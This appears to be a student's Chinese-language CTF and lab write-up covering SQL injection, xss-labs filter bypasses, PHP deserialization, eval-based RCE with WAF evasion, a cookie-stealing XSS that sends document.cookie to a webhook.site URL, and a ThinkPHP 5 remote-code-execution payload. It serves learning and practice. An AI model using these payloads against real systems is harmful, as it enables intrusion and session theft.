- 而跳过了密码识别这个环节 因为被我们注释掉了
- 所以随便敲一个密码登陆就行
- 这样子就顺利的登陆进去啦

![image-20240310091834082](./images/189.webp)

- 登陆成功就拿到flag

### SQL注入小测试-normal

- 首先看一下下提示（虽然好像没什么用）

![image-20240310092617397](./images/190.webp)

- 进入登陆界面 emmmm用admin试一下

![image-20240310092636381](./images/191.webp)

- 那测试一下注入点吧

![image-20240310092656626](./images/192.webp)

- 用1‘的时候报错 说明存在闭合

![image-20240310092716636](./images/193.webp)

- 加上#注释掉后面的内容 就可以输入id

![image-20240310094016775](./images/194.webp)

- 那么就可以在id里面进行一些操作了
- 这里我们先判断列数：
- 先试一下2

![image-20240310092901386](./images/195.webp)

- 再试一下3

![image-20240310092934532](./images/196.webp)

- 试4的时候发现报错 就是不存在第4列的意思

![image-20240310092953779](./images/197.webp)

- 4以后的都不行了
- 于是确认列数为3

![image-20240310093043460](./images/198.webp)

- 查询一下看看哪里有回显

![image-20240310093117428](./images/199.webp)

- 欸 发现第2列有回显内容
- 那就可以用来判断语句了
- 先查数据库名

![image-20240310093238755](./images/200.webp)

- 再查表名

```
-1' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='normal'#
```

![image-20240310093418794](./images/201.webp)

- 接下来查字段名也就是列名

```
-1' union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'#
```

![image-20240310093629606](./images/202.webp)

- 查询到username和password这两个字段名
- 最后查它们的具体内容

```
-1' union select 1,group_concat(username,':',password),3 from users#
```

![image-20240310093734752](./images/203.webp)

- flag就在password里

### SQL注入小测试-hard

![image-20240310114717280](./images/204.webp)

- 先测试注入

![image-20240310114736263](./images/205.webp)

- 判断应该是单引号闭合

![image-20240310114750142](./images/206.webp)

- 判断一下列数

![image-20240310114815083](./images/207.webp)

![image-20240310115056025](./images/208.webp)

- 发现列数4不存在

![image-20240310114839115](./images/209.webp)

- 确认列数为3后我们来查询一下看看哪个位置有回显

![image-20240310114903598](./images/210.webp)

- 发现都没有回显！
- 只有登陆成功和密码错误
- 于是采用布尔盲注

布尔盲注需要用到python脚本，鉴于还没学习python语法 这里暂时没办法自己写脚本>_<

但是思路可以记一下

- 先通过盲注来测试数据库的长度，类似靶场里的第五题 通过是否显示：“欢迎登陆”来判断我们的语句是否正确
- 再获取数据库名 这里就需要对每一个字母都进行判断 相当于设置两个循环语句
- 获取数据库名后再爆取表名 同样用ascii函数 对每一个字母判断一轮 然后一次次地获取整条字符串的信息
- 然后以类似的方法获取字段名 其实和联合注入的方法有些类似
- 然后在表里获取我们要的flag就行了 按照上一题的逻辑应该是放在“password”里面
- 可见 如果不写脚本的话 布尔盲注的计算量是比较庞大的

# Week 3

## XSS攻击靶场[xss-labs]

在学习完xss的基本知识后，来练练靶场熟悉一下题目吧~

- 先来了解一下这个靶场
- xss就是让其执行**js代码**
- 一般验证的都是alert()这个方法
- 所以xss-lab给alert加了一个事件
- 只要检测到我们**运行了alert()**
- 就会弹出完成的不错，并且重定向到下一关

### level-1

- 首先我们进入靶场，并没有发现输入框

![image-20240314181229876](./images/211.webp)

- 查看一下源代码

![image-20240314173837644](./images/212.webp)

- GET传参，直接在url处添加参数
- 把参数用script替代 就可以实现xss
- 下面是弹窗的script标签代码：

```
<script>alert(1)</script>
```

![image-20240314181504292](./images/213.webp)

- 这样子就完成了第一关

![image-20240314181655871](./images/214.webp)

### level-2

- 下面进入第二关

![image-20240314182441750](./images/215.webp)

- 我们来分析一下源代码

```
<!DOCTYPE html><!--STATUS OK--><html>
<head>
<meta http-equiv="content-type" content="text/html;charset=utf-8">

<script>
window.alert = function()
{
confirm("完成的不错！");
 window.location.href="level3.php?writing=wait";
}
</script>
/*window.alert 覆盖了默认的 alert 函数，当调用 alert 函数时，会触发一个确认框。
确认框显示消息 "完成的不错！"。
如果用户点击确认，将会重定向到 "level3.php?writing=wait" 页面。
这段代码的目的是在用户完成某个任务后，自动跳转到下一个级别的页面。*/

<title>欢迎来到level2</title>//<title> 标签设置网页标题为 "欢迎来到level2"。

</head>
<body>
<h1 align=center>欢迎来到level2</h1>//<h1> 标签用于在网页中居中显示标题 "欢迎来到level2"。

<?php
ini_set("display_errors", 0);//ini_set("display_errors", 0); 禁用错误显示，以防止显示敏感信息。

$str = $_GET["keyword"];//$_GET["keyword"] 获取通过 GET 请求传递的名为 "keyword" 的参数的值。

echo "<h2 align=center>没有找到和".htmlspecialchars($str)."相关的结果.</h2>".'<center>//在网页中显示没有找到与用户输入的 "keyword" 参数相关的结果。

<form action=level2.php method=GET>//创建一个表单，将数据提交到 "level2.php" 页面，并使用 GET 方法。

<input name=keyword  value="'.$str.'">//创建一个输入框，用于输入搜索关键字，并将之前用户输入的 "keyword" 参数的值作为默认值。

<input type=submit name=submit value="搜索"/>//创建一个提交按钮，用于提交搜索表单。
</form>
</center>';
?>

<center><img src=level2.png></center>//用于在网页中居中显示一个名为 "level2.png" 的图像。

<?php
echo "<h3 align=center>payload的长度:".strlen($str)."</h3>";//在网页中显示用户输入的 "keyword" 参数的长度。
?>
</body>
</html>
```

以下是代码的主要部分：

1. `window.alert` 覆盖了默认的 `alert` 函数，当调用 `alert` 函数时，会触发一个确认框。
   - 确认框显示消息 “完成的不错！”。
   - 如果用户点击确认，将会重定向到 “level3.php?writing=wait” 页面。
   - 这段代码的目的是在用户完成某个任务后，自动跳转到下一个级别的页面。
2. `<title>` 标签设置网页标题为 “欢迎来到level2”。
3. `<h1>` 标签用于在网页中居中显示标题 “欢迎来到level2”。
4. PHP 代码部分：
   - `ini_set("display_errors", 0);` 禁用错误显示，以防止显示敏感信息。
   - `$_GET["keyword"]` 获取通过 GET 请求传递的名为 “keyword” 的参数的值。
   - `echo "<h2 align=center>没有找到和".htmlspecialchars($str)."相关的结果.</h2>";` 在网页中显示没有找到与用户输入的 “keyword” 参数相关的结果。
   - `<form action=level2.php method=GET>` 创建一个表单，将数据提交到 “level2.php” 页面，并使用 GET 方法。
   - `<input name=keyword value="'.$str.'">` 创建一个输入框，用于输入搜索关键字，并将之前用户输入的 “keyword” 参数的值作为默认值。
   - `<input type=submit name=submit value="搜索"/>` 创建一个提交按钮，用于提交搜索表单。
   - `echo "<h3 align=center>payload的长度:".strlen($str)."</h3>";` 在网页中显示用户输入的 “keyword” 参数的长度。
5. `<center><img src=level2.png></center>` 用于在网页中居中显示一个名为 “level2.png” 的图像。

---

- 从源代码中我们可以看到
- 这次参数变成了keyword
- 并且从页面获取参数之后，参数保存在str中

---

**补充：**

#### htmlspecialchars() 函数

`htmlspecialchars()`把预定义的字符 “<” （小于）和 “>” （大于）转换为 **HTML 实体**：

---

也就是说不能使用**< >**这一类，那就用：

```
"onmouseover="alert(1)
```

- 注意：“**=**”在引号里面！！！

![image-20240314183913489](./images/216.webp)

---

**补充：**

#### onmouseover

- `onmouseover`是一种JavaScript事件
- `onmouseover` 事件会在鼠标指针移动到指定的元素上时发生

---

- 所以当鼠标移至弹窗上时就会显示：

![image-20240314183920759](./images/217.webp)

---

- 当然了也可以直接在url处直接输入

![image-20240314184200140](./images/218.webp)

- 结果如下：

![image-20240314184323979](./images/219.webp)

- 这里会冒出一个新的输入框，把鼠标移至上面就会显示弹窗啦

![image-20240314184337571](./images/220.webp)

### level-3

- 来到第三关

![image-20240314185101735](./images/221.webp)

- 还是来先分析一下源代码吧

```
<!DOCTYPE html><!--STATUS OK--><html>
<head>
<meta http-equiv="content-type" content="text/html;charset=utf-8">
<script>
window.alert = function()
{
confirm("完成的不错！");
 window.location.href="level4.php?keyword=try harder!";
}
</script>
<title>欢迎来到level3</title>
</head>
<body>
<h1 align=center>欢迎来到level3</h1>

<?php
ini_set("display_errors", 0);
$str = $_GET["keyword"];
echo "<h2 align=center>没有找到和".htmlspecialchars($str)."相关的结果.</h2>"."<center>
<form action=level3.php method=GET>
<input name=keyword  value='".htmlspecialchars($str)."'>
<input type=submit name=submit value=搜索 />
</form>
</center>";
?>

<center><img src=level3.png></center>
<?php
echo "<h3 align=center>payload的长度:".strlen($str)."</h3>";
?>
</body>
</html>
```

以下是代码的主要部分：

1. `window.alert` 覆盖了默认的 `alert` 函数，当调用 `alert` 函数时，会触发一个确认框。
   - 确认框显示消息 “完成的不错！”。
   - 如果用户点击确认，将会重定向到 “level4.php?keyword=try harder!” 页面。
   - 这段代码的目的是在用户完成某个任务后，自动跳转到下一个级别的页面。
2. `<title>` 标签设置网页标题为 “欢迎来到level3”。
3. `<h1>` 标签用于在网页中居中显示标题 “欢迎来到level3”。
4. **PHP 代码部分：**
   - `ini_set("display_errors", 0);` 禁用错误显示，以防止显示敏感信息。
   - `$_GET["keyword"]` 获取通过 **GET** 请求传递的名为 “**keyword**“ 的参数的值。
   - `echo "<h2 align=center>没有找到和".htmlspecialchars($str)."相关的结果.</h2>";` 在网页中显示没有找到与用户输入的 “keyword” 参数相关的结果。
   - `<form action=level3.php method=GET>` 创建一个表单，**将数据提交到 “level3.php” 页面，并使用 GET 方法。**
   - `<input name=keyword value='".htmlspecialchars($str)."'>` 创建一个输入框，用于输入搜索关键字，**并将之前用户输入的 “keyword” 参数的值作为默认值。**
   - `<input type=submit name=submit value=搜索 />` 创建一个提交按钮，用于**提交搜索表单。**
   - `echo "<h3 align=center>payload的长度:".strlen($str)."</h3>";` 在网页中显示用户输入的 “keyword” 参数的长度。
5. `<center><img src=level3.png></center>` 用于在网页中居中显示一个名为 “level3.png” 的图像。

---

- 这道题也同样用了htmlspecialchars()，将属性里的输出进行了实体编码，不能用< >
- 但是题目中htmlspecialchars()只给了一个参数，没给第二个flags参数
- 所以flags为默认，仅编码双引号，我们用**单引号**试试

![image-20240314191012897](./images/222.webp)

```
'onmouseover='alert(1)
```

![image-20240314191100939](./images/223.webp)

- 成功弹出alert提示

![image-20240314191130158](./images/224.webp)

### level-4

- 进入第四关

![image-20240314191213382](./images/225.webp)

- 观察源代码 没有太大区别
- 只是多了对< >的过滤

```
$str2=str_replace(">","",$str);
$str3=str_replace("<","",$str2);
```

![image-20240314191514331](./images/226.webp)

- 可见<和>会被替换成空

但是我们用的是属性，而不是标签，所以用第2题的方法即可

```
"onmouseover="alert(1)
```

![image-20240314191655503](./images/227.webp)

![image-20240314191734451](./images/228.webp)

(这边我试了第3关的做法 即单引号 但不行)

### level-5

- 通过分析源代码可知
- 这道题过滤了**script**标签和**on**关键字

![image-20240314192258702](./images/229.webp)

因此这道题用**伪协议**进行绕过：

```
"><a href="javascript:alert(1)">
```

![image-20240314192633505](./images/230.webp)

- 点击

![image-20240314192705725](./images/231.webp)

- 即可通关

![image-20240314192853539](./images/232.webp)

### level-6

- 这道题看似过滤了一大堆东西：
- `script`
- `on`
- `src`
- `data`
- `href`

![image-20240314194021501](./images/233.webp)

但是！！！

- **html**对**大小写**不敏感！

#### 解法一：

- on被过滤替换了，但是我们可以使用**ON**

![image-20240314194209266](./images/234.webp)

![image-20240314194336711](./images/235.webp)

#### 解法二：

- href被过滤了，但是可以用HREF

![image-20240314194418688](./images/236.webp)

- 同样点击这地方 显示弹窗

![image-20240314194409342](./images/237.webp)

![image-20240314194456657](./images/238.webp)

### level-7

- 来到第七关

![image-20240314194659220](./images/239.webp)

- 我们来分析一下代码
- 与上一题相比，同样有一大堆过滤
- 最大的差别在于**strtolower()**函数：对**大小写**限制
- 导致上一题的解法不能使用

![image-20240314194941552](./images/240.webp)

---

**补充：**

#### strtolower()函数

`strtolower()` 函数**把字符串转换为小写**

- 一般用于限制大小写，即过滤大小写

![image-20240314194807610](./images/241.webp)

---

- 于是采用**双写绕过**

```
"oonnmouseover="alert(1)
```

![image-20240314195424336](./images/242.webp)

![image-20240314195434607](./images/243.webp)

### level-8

看一下源代码：

![image-20240314200353307](./images/244.webp)

- 这下不是替换为空了
- 而是加到**href**里的，正好我们直接用伪协议了

但是代码里面进行了**script**的替换

- 那我们只要让代码识别不出是script就行
- 把script里面随便一个字母通过**html编码**，
- 然后再通过**url编码**

以s字母为例：

- 我这边用的是bp进行编码

![image-20240314200625040](./images/245.webp)

得到**s**的编码值：

`%26%23%78%37%33%3b`

于是：

```
java%26%23%78%37%33%3bcript:alert(1)
```

![image-20240314200919391](./images/246.webp)

- 回车

![image-20240314200959130](./images/247.webp)

- 点一下友情链接

![image-20240314201012559](./images/248.webp)

### level-9

- 查看源代码

![image-20240314201151740](./images/249.webp)

可以看到又加了个限制：链接里面必须得有http://关键字

- 那简单，我们alert里面不输出1，输出**http://**不就好了
- 但是alert(“http://”)时，双引号被过滤了！
- 所以还得用同样的方法，对**双引号**先**html** 再**URL**进行编码

**s**编码：%26%23%78%37%33%3b

**“**编码：%26%23%78%32%32%3b

```
java%26%23%78%37%33%3bcript:alert(%26%23%78%32%32%3bhttp://%26%23%78%32%32%3b)
```

- 在url处输入，不要在输入框输入（不知为何 但不行）

![image-20240314201638836](./images/250.webp)

![image-20240314201742434](./images/251.webp)

### level-10*

- 这道题不太一样，从源代码中可以看到：
- 我们需要注入的参数应该是t_sort,而不是keyword！

![image-20240314224435693](./images/252.webp)

- form表单里面的不能忽略，如果是黑盒就要一个个试了

![image-20240314222502845](./images/253.webp)

- 这道题没有输入框，我们在url输入参数：

```
t_sort=" onmouseover="alert(1)
```

![image-20240314222613261](./images/254.webp)

![image-20240314222634516](./images/255.webp)

- 注入发现没反应

![image-20240314222657452](./images/256.webp)

- F12 删除这个hidden

![image-20240314223038308](./images/257.webp)

- 删除后出现输入框

![image-20240314222805618](./images/258.webp)

- 鼠标移至输入框上即可

![image-20240314223052966](./images/259.webp)

**补充**

#### hidden属性

hidden 属性可以对元素进行隐藏。

- 隐藏的元素不会被显示
- 在本题中hidden用于隐藏输入框，因此我们需要手动删除hidden

#### Tips

该删哪个hidden？

- 得分析源代码

![image-20240314223156858](./images/260.webp)

- 如本题，则删t_sort处的hidden

### level-11

- 这道题的参数不是get也不是post，而是来源于http请求头的Referer字段

![image-20240314224610611](./images/261.webp)

- 因此这里要删除的hidden是：

![image-20240314224629524](./images/262.webp)

---

**重点**

- 这里要修改的参数应该是**t_ref**!

---

- 首先**F12**打开控制台 **Ctrl+F**找到**hidden**

![image-20240314225928285](./images/263.webp)

- 第二步修改t_ref出的value参数值

![image-20240314230208987](./images/264.webp)

- 第三步删除**hidden**

![image-20240314230327875](./images/265.webp)

- 出现输入框

![image-20240314230403137](./images/266.webp)

- 鼠标移至其上即可

![image-20240314230417607](./images/267.webp)

### level-12

- 与上一关方法相同
- 唯一不一样的就是这次是在**user-agent**字段

![image-20240314230832660](./images/268.webp)

- 类似的，第一步修改value参数值

```
" onmouseover="alert(1)
```

![image-20240314231052372](./images/269.webp)

- 第二步删除hidden

![image-20240314231054486](./images/270.webp)

- 删除后如下：

![image-20240314231055689](./images/271.webp)

- 页面出现输入框，鼠标移至其上即可通关

![image-20240314231056930](./images/272.webp)

### level-13

- 与前两题一样的思路方法
- 只不过参数变为了**cookie**

![image-20240314231510425](./images/273.webp)

- 第一步 修改**t_cook**处的value参数值为

```
" onmouseover="alert(1)
```

![image-20240314231825001](./images/274.webp)

![image-20240314231829635](./images/275.webp)

- 第二步 删除**hidden**

![image-20240314231902942](./images/276.webp)

- 出现显示框：

![image-20240314231914664](./images/277.webp)

- 鼠标移至显示框上，出现弹窗~

![image-20240314231948604](./images/278.webp)

![image-20240314165339177](./images/279.webp)

level-14

level-15

level-16

level-17

level-18

level-19

level-20

## Web

### unserialize-1

- 首先打开链接发现页面为空白
- 应该是只有出flag的时候才会回显

![image-20240316202501524](./images/280.webp)

- 我们来分析一下源代码

![image-20240316202254082](./images/281.webp)

```
<?php

$flag = 'ROIS{test}';
class Name
{
    public $name;
    public $password;
    public function __get($name) {
        echo $this->name;
        return $name;
    }

    public function __wakeup() {
        if($this->password!=null){
            echo $this->password;
        }
        else{
            echo $this->name;
        }
    }

    public function __toString() {
        global $flag;
        echo $flag;
        return "nice";
    }

}
unserialize($_GET['input']);
```

- 涉及到`__wakeup()`和`__toString()`的两个魔术方法
- 从代码中可以看出，当__tostring()被调用时就会echo出flag

那么问题就转化为如何触发__tostring():

- __tostring()将对象被作为字符串中过程中会自动调用

---

- 下面我们自己写一个php

```
<?php
$flag = 'ROIS{test}';
class Name
{
    public $name;
    public $password;
    public function __construct($name,$password){
        $this->name = $name;
        $this->password = $password;
    }
}
$a = new Name('Moose','412');
$input = new Name('Moose',$a);
echo serialize($input);
```

- 并打印出序列化后的字符串

![image-20240316202155438](./images/282.webp)

- 输出打印

![image-20240316202201247](./images/283.webp)

- 得到序列化后的字符串

![image-20240316202204775](./images/284.webp)

- 在url后加上**/?input=**

`O:4:"Name":2:{s:4:"name";s:5:"Moose";s:8:"password";O:4:"Name":2:{s:4:"name";s:5:"Moose";s:8:"password";s:3:"412";}}`

![image-20240316202216066](./images/285.webp)

- 拿到flag！！！

![image-20240316202217359](./images/286.webp)

### XSS-1

- 首先进入靶场，有一个输入框

![image-20240317153931714](./images/287.webp)

- 分析一下源代码

```
<script>
	function report(){
		document.location = `http://${document.location.hostname}:8001/report.html?e=`+btoa(document.querySelector('#input-textarea').value)
	}

	function execute(payload){
		try{
			let parsed = acorn.parse(payload, { ecmaVersion: 'latest' }).body;
			alert(eval(payload));
		} catch(e){
			alert('Error: '+e);
		}
	}

	window.onload = _=>{
		let p = (new URLSearchParams(document.location.search)).get('e');
		if(p) execute(atob(p));
	}
</script>
```

- 注意到alert（eval(payload));

![image-20240317154304734](./images/288.webp)

![image-20240317154257694](./images/289.webp)

- 说明输入后的指令由eval执行，并且本题没有如何过滤

也就是说 构造payload时不需要加JavaScript标签，**直接构造payload即可**

```
https://webhook.site
```

- 这道题考察的是通过XSS外带Cookie，那么就要借助webhook
- 并且大概率flag就是admin用户的Cookie

![image-20240317154644009](./images/290.webp)

- 构造payload如下：

```
window.open('https://webhook.site/00e2409d-d2b6-434e-b23b-7afacd0f2c4a?'+document.cookie)
```

- 通过window.open发起HTTP请求
- document.cookie是我们要带回的Cookie的所在位置
- 单引号之间的url即webhook产生的唯一url，没有服务器的情况下可以代替端口

![image-20240317155126458](./images/291.webp)

- 我们来点击calculate来测试一下
- 即获取我们本机上的 刚刚自己设置的一个Cookie

点击calculate

![image-20240317155241216](./images/292.webp)

- 查看我们的webhook

![image-20240317155316778](./images/293.webp)

- 可以看到我们的cookie值成功被带回

---

- `Calculate`就是我们自己去触发，带回这个网页上的Cookie（默认是没有的，需要我们自己加一个）
- `Share`就是模拟受害者（**admin**）去点击链接，并带回admin的**Cookie**（**flag**）

---

下面就可以带回admin的**cookie** 也就是**flag**了：

- 点击share with admin
- 后台会自动有机器人替我们点击产生的链接
- 同理我们就能获取admin的flag了

![image-20240317155538201](./images/294.webp)

- 回到webhook查看

![image-20240317155723493](./images/295.webp)

- 拿到flag

**补充**

如果webhook接收达到上限，可以通过以下方法删除cookie，重新生成url：

- F12打开控制台，从应用程序中找到对应链接的Cookie

![image-20240317155924298](./images/296.webp)

- 删除已有Cookie

![image-20240317160000301](./images/297.webp)

- 然后点击**+ New**即可

![image-20240317160032938](./images/298.webp)

### ez_rce

- 进入靶场，分析以下php代码

![image-20240317230218697](./images/299.webp)

- 当a=ok时，再传b
- `eval` 函数可以动态执行字符串中的 PHP 代码
- `backDoor::evalTest($_GET['b']);`调用 `backDoor` 类的静态方法 `evalTest`，执行 `eval($param);`语句

`?a=ok&b=system('cat /flag');`其中的`system()`函数可以执行系统命令，与此函数类似的还有`system（），exec（），shell_exec（），passthru（）， pcntl_exec（）， popen（）， proc_open（），反引号`

- 打开HackBar

![image-20240317230123453](./images/300.webp)

- 构造出playroad：
- 列出目录所有文件

  ```
  ?a=ok&b=system('ls /');
  ```

![image-20240317230126379](./images/301.webp)

- flag应该在根目录下
- 用cat找出：

```
/?a=ok&b=system('cat /flag');
```

(别忘了最后的“**；**”)

- 然后就可以获取flag了

![image-20240317230127879](./images/302.webp)

**补充**

- 这道题的flag是可以输出的，因此只要cat就能得到flag
- 那如果题设没有给flag设置echo呢？
- 方法如下，构造payload：

```
?a=ok&b=system('cat /flag|base64')；
```

- 也就是加上`|base64`
- 意思是对flag进行base64编码

![image-20240317230133735](./images/303.webp)

- 这样得到编码后的数据`Uk9JU3tldmFsX2lzX2Rhbmdlcm91c359`
- 再将其进行base64解码即可得到**flag**

![image-20240317231623733](./images/304.webp)

### ez_rce_plus

- 首先分析一下源代码

```
<?php
highlight_file(__FILE__);

if (@$_SERVER['HTTP_KEY'] !== "Nzc2NTZjNjU2MzZmNmQ2NTVmNzQ2ZjVmNzI2ZjY5NzMyMQ==")
    die("authentication failed!!");
else{
    $nameFunction = htmlspecialchars(@$_POST["function"]); unset($_POST["function"]);
    if(!$nameFunction) $nameFunction = htmlspecialchars(@$_POST["action"]); unset($_POST["action"]);
    $nameFunction = waf($nameFunction);
    $nameFunction = explode("/",$nameFunction);
    $nameFunction = $nameFunction[1];
    if($nameFunction){
        $params = array();
        forEach($_POST as $key => $item){
            $item = waf($item);
            array_push($params, $item); unset($_POST[$key]);
        }
        $base64 = false; if(isset($_SERVER["HTTP_BASE64"])){ $base64 = $_SERVER["HTTP_BASE64"] === 'true' ? true : false; }
        $params = join("','", $params); $eval = $nameFunction."('".$params."')"; $return = eval('return '.$eval.";"); echo jsonEncode($return, $base64);
    }
}

function jsonEncode($value, $base64_encode = true){
    $value = json_encode($value, JSON_PRETTY_PRINT);
    if($base64_encode) $value = base64_encode($value);
    return $value;
}

function waf($input) {
    $blacklist = ['system', 'exec', 'flag'];

    foreach ($blacklist as $word) {
        $input = str_replace($word, '', $input);
    }

    return $input;
}
```

- 可以看到页面底端有显示错误
- 这是因为请求头值不符合

```php
if (@$_SERVER['HTTP_KEY'] !== "Nzc2NTZjNjU2MzZmNmQ2NTVmNzQ2ZjVmNzI2ZjY5NzMyMQ==")
    die("authentication failed!!");
```

- 这段代码检查 HTTP 请求头中的 `HTTP_KEY` 值是否等于 “Nzc2NTZjNjU2MzZmNmQ2NTVmNzQ2ZjVmNzI2ZjY5NzMyMQ==”。如果不相等，则输出 “authentication failed!!” 并终止脚本的执行。

![image-20240316155046346](./images/305.webp)

- 于是第一步先在http加入请求头

```
key
Nzc2NTZjNjU2MzZmNmQ2NTVmNzQ2ZjVmNzI2ZjY5NzMyMQ==
```

![image-20240316155049425](./images/306.webp)

- 然后观察代码

![image-20240316155051878](./images/307.webp)

- 考虑利用`system()`等函数读取根目录下的flag文件
- 由于system被列为黑名单，所以采用双写绕过

![image-20240316155054347](./images/308.webp)

- 最后查找flag
- 同样也需要双写绕过

![image-20240316155057007](./images/309.webp)

- 获取flag

![image-20240316155119839](./images/310.webp)

### ez_rce_with_full_waf

- 打开页面，可以看到跟上一题不太一样，有一大堆的黑名单

![image-20240317232245605](./images/311.webp)

- 主要的区别在于waf函数

```
function waf($input) {
    $blacklist = ['system', 'exec', 'flag' ,'`' ,'eval' ,'call' ,'$' ,'php' ,'require' , '_' , 'file' ,'show' , 'include', '\'' , '"' , '.'  , '<' , '>' ];

    foreach ($blacklist as $word) {
        $input = str_replace($word, 'hack!', $input);
    }

    return $input;
}
```

- 可以看到，除了把大部分能想到的字符串都列为黑名单以外
- 还引用了replace函数，会将黑名单的字符串替换成‘**hack！**‘
- 也就是说不能用双写绕过了

但是代码中，有一处漏洞：

- 此时的`$nameFunction`，没有进行任何的waf过滤，因此可以不设置`$_POST["function"]`参数而使用`$_POST["action"]`

![image-20240317234021078](./images/312.webp)

- 于是我们不用**function**，用**action**试试：

```
action=/system&Moose=ls /
```

![image-20240317234644478](./images/313.webp)

- 但是**flag**会被替换成`hack！`，该怎么绕过呢？
- 我们可以使用`linux`系统的通配符如`？`、`[]`，将`flag`写成`fla?`

于是构造payload

```
action=/system&Moose=cat /fla?
```

**注意！**（小细节）

- 这里`action=`后面记得加上`/`
- `ls`和`/`之间要加个空格

**补充：**

另外

- 由于**php**是大小写不敏感的
- 所以 如果要用function的话，可以把`system`改为`System`

即构造**payload**：

```
function=/System&Moose=cat /fla?
```

![image-20240317234351973](./images/314.webp)

- 也可以获取到**flag**~

## 攻防世界

### unserialize3

- 本题需要利用反序列化字符串来进行解题，根据源码提示我们需要构造code

![image-20240316161140735](./images/315.webp)

- 这里我们进行先对其序列化

![image-20240316161514783](./images/316.webp)

![image-20240316161517352](./images/317.webp)

- 得到

```
O:4:"xctf":1:{s:4:"flag";s:3:"111";}
```

![image-20240316161518421](./images/318.webp)

- 下面构造payload

本题序列化字符串的标准格式：

- O:<类名的长度>:“<类名>”:<成员属性的个数>:{S:…
- 这里我们将属性个数由**1**改为**2**进行绕过。

![image-20240316161520055](./images/319.webp)

- 在原页面的url处添加code的值

![image-20240316161524949](./images/320.webp)

- 成功获得flag！

![image-20240316162101743](./images/321.webp)

### php_rce

我们来练一下攻防世界的rce

- 首先进入场景
- 可以看到打开后是一个ThinkPHP V5的界面
- 判断一下这是一个使用TinkPHP框架开发的
- 然后尝试去网上找相关的payload

![image-20240318000412925](./images/322.webp)

- 构造payload：

```
index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=whoami
```

![image-20240318000417850](./images/323.webp)

![image-20240318000421530](./images/324.webp)

- 然后我们可以自由构造指令来寻找flag
- 按套路来说，应该是先找目录

```
ls /
```

![image-20240318000430020](./images/325.webp)

- 列出目录
- 可以看到有一个flag目录

![image-20240318000434647](./images/326.webp)

- 然后我们用cat来进入目录，获取flag

```
cat /flag
```

![image-20240318000436564](./images/327.webp)

- 成功拿到**flag！！！**

![image-20240318000437550](./images/328.webp)
